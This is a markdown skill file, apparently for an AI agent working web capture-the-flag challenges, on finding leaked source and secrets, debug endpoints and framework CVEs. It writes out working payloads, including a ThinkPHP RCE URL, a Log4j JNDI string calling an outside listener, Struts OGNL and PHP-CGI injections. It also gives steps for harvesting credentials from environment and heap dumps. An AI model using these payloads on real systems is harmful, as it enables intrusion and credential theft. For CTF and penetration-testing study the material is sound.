---
id: web/source-framework-cve
title: Source Leaks, Debug Endpoints & Framework CVEs
domain: web
tags: [source-leak, git, env, debug, actuator, spring, thinkphp, laravel, flask, django, wordpress, log4j, cve, nuclei]
triggers: [source, backup, git, env, debug, swagger, actuator, phpinfo, framework, version, cve, nuclei, error]
summary: Recover leaked source/config, abuse debug endpoints, and fingerprint frameworks for known CVE exploitation.
---
# Source Leaks, Debug Endpoints & Framework CVEs

## 1. Source & Secret Leakage
Check common paths with `curl -sk`:
```text
/.git/HEAD            /.git/config          /.svn/entries
/.env                 /.env.bak            /config.php.bak
/backup.zip           /www.zip             /source.zip
/app.js.map           /main.js.map         /webpack.config.js
/Dockerfile           /docker-compose.yml  /.dockerignore
/package.json         /composer.json       /requirements.txt
/proc/self/environ    /server-status       /phpinfo.php
```
- If `.git/HEAD` leaks, use `git-dumper` style manual fetch: `git clone` won't work directly; fetch `.git/objects` or use Python `dulwich` if installed; otherwise fetch `/.git/logs/HEAD`, `/.git/index`, `/.git/config` for repo URL/creds and reconstruct via `curl` of known object paths.
- Decode `.map` source maps to recover original JS/TS source and hidden API routes/secrets.
- Search all leaks with `rg -i 'flag|secret|key|token|password|api[_-]?key|db_' artifacts/`.

## 2. Debug & Admin Endpoints
- Python: Flask debug PIN (`/console`), Django `DEBUG=True` error pages, FastAPI `/docs`, `/openapi.json`.
- Java/Spring: `/actuator`, `/actuator/env`, `/actuator/heapdump`, `/actuator/mappings`, `/actuator/loggers`, `/jolokia`, `/h2-console`, `/swagger-ui.html`.
- PHP: `phpinfo()`, Laravel `/_ignition/execute-solution` (CVE-2021-3129), `whoops` error pages, ThinkPHP `/index.php?s=...`.
- Node: `node_modules` exposure, `/debug/pprof`, Next.js `_next` source maps, `__NEXT_DATA__` secrets.
- Nginx/Apache: `/server-status`, `/nginx_status`, path traversal via misconfig, `X-Accel-Redirect` header abuse.

## 3. Framework Fingerprint -> Known CVEs
| Fingerprint | Try |
| :--- | :--- |
| Spring Boot + Actuator env | `/actuator/env` -> `spring.cloud.function.routing-expression` RCE (CVE-2022-22963) or `/actuator/gateway/routes` SpEL (CVE-2022-22947) |
| Log4j (Java, user-controlled headers) | `${jndi:ldap://<listener>/a}` in `User-Agent`, `X-Forwarded-For`, params (CVE-2021-44228); check egress/DNS |
| ThinkPHP 5.x | `/index.php?s=index/\think\app/invokefunction&function=call_user_func_array&vars[0]=system&vars[1]=id` |
| Laravel + Ignition | `/_ignition/execute-solution` with `MakeViewVariableOptionalSolution` -> `phar://` deserialization / log RCE |
| Apache Struts2 | OGNL in `Content-Type` or `%{(#_='multipart/form-data')...}` (S2-045/S2-046/S2-061) |
| Tomcat | `/manager/html` default creds, AJP Ghostcat (port 8009), PUT JSP if readonly=false |
| WordPress | `/wp-json/wp/v2/users`, `/xmlrpc.php`, plugin/theme CVEs via `readme.txt` versions |
| Drupal | `/CHANGELOG.txt` version, Drupalgeddon2/3 (`/user/register?element_parents=...`) |
| Apache/Nginx path info | `/.php`, `/index.php/`, `?%ADd+allow_url_include%3d1` (CVE-2024-4577 PHP-CGI on Windows) |
| Jenkins | `/script`, `/manage`, unauthenticated build/CLI |
| Grafana/Prometheus/Consul/etcd | default ports 3000/9090/8500/2379, unauth dashboards/config |

- Always verify version first (`/actuator/info`, `Server` header, `readme.txt`, `CHANGELOG`) before firing a CVE payload.
- Once you know the product/version, use the local nuclei index first: `witchtrial-cve "<product>"` or `witchtrial-cve CVE-YYYY-NNNNN`; read the matched YAML and replay with curl/Python or a single `nuclei -duc -u http://TARGET -t <yaml>`. Never scan the full template tree. See skill `web/cve-nuclei-repro`.
- Use offline `cve-search-mcp` if available: `mcpctl call cve-search-mcp <tool> '{"query":"<product> <version>"}'`.

## 4. Post-Exploitation & Flag Hunt
- Read env/config via `/actuator/env`, `.env`, source leaks -> DB creds, cloud keys, flag variables.
- Check heapdump (`/actuator/heapdump`) with `strings`/`rg` for flags and credentials.
- If RCE: `cat /flag`, `find / -name '*flag*' 2>/dev/null`, check `/proc/1/environ`.

## Pitfalls
- CVE payloads can crash old services; verify version and use the least destructive variant first.
- Record framework/version and working CVE payload in `facts.jsonl`.
